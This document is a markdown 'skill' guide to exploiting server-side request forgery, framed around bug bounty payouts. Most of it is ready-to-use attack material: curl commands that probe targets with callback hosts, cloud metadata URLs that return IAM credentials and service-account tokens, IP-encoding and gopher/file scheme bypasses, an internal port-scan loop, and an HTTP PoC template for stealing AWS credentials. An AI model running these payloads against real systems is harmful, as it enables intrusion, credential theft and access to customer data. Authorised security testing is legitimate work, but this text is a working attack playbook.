# Skill: SSRF (Server-Side Request Forgery)

## Why SSRF Pays
- Cloud metadata access (169.254.169.254) = Critical at almost every program
- Internal service access = High
- Blind SSRF confirmed with Collaborator = Medium minimum

## High-Signal Parameters
```
?url=      ?webhook=    ?fetch=     ?callback=
?redirect= ?uri=        ?endpoint=  ?target=
?src=      ?dest=       ?path=      ?file=
```

## Phase 1: Detect SSRF
```bash
# Use Burp Collaborator or interactsh
COLLAB="yoursubdomain.burpcollaborator.net"
curl -s "https://target.com/api/fetch?url=http://$COLLAB" -H "Authorization: Bearer TOKEN"

# Or use interactsh-client
interactsh-client &
# Note the generated subdomain, e.g. abc123.interact.sh
```

## Phase 2: Cloud Metadata (Critical)
```bash
# AWS IMDSv1 (older, more vulnerable)
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/

# AWS IMDSv2 (need token first - often still exploitable via SSRF)
http://169.254.169.254/latest/api/token  # PUT request needed

# GCP
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header required: Metadata-Flavor: Google

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Header required: Metadata: true

# Digital Ocean
http://169.254.169.254/metadata/v1/
```

## Phase 3: Bypass Techniques
```bash
# IP encoding bypasses (for 169.254.169.254)
http://2130706433/              # Decimal: 127.0.0.1
http://0x7f000001/              # Hex: 127.0.0.1
http://0177.0.0.1/              # Octal: 127.0.0.1
http://127.1/                   # Short form
http://[::ffff:169.254.169.254] # IPv6
http://169.254.169.254.nip.io   # DNS that resolves to itself

# Scheme bypasses
gopher://internal-host:6379/    # Redis via Gopher
file:///etc/passwd              # File read
dict://internal:11211/stat      # Memcached
```

## Phase 4: Internal Service Discovery
```bash
# Scan common internal ports via SSRF
for port in 80 443 8080 8443 3000 5000 8000 9200 6379 11211; do
  curl -s "https://target.com/fetch?url=http://localhost:$port/" 
done

# Common internal paths to try
http://localhost/admin
http://localhost/internal
http://10.0.0.1/
```

## Proving Impact (Critical)
Show: "Using the SSRF, I retrieved AWS IAM credentials:"
```
Access Key: ASIA...
Secret Key: ...
Session Token: ...
```
Then: "These credentials allow an attacker to access AWS services including S3 buckets containing customer data."

## PoC Template
```http
POST /api/webhook/create HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer <your_token>

{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "callback": true}
```
Response proves SSRF via returned AWS metadata.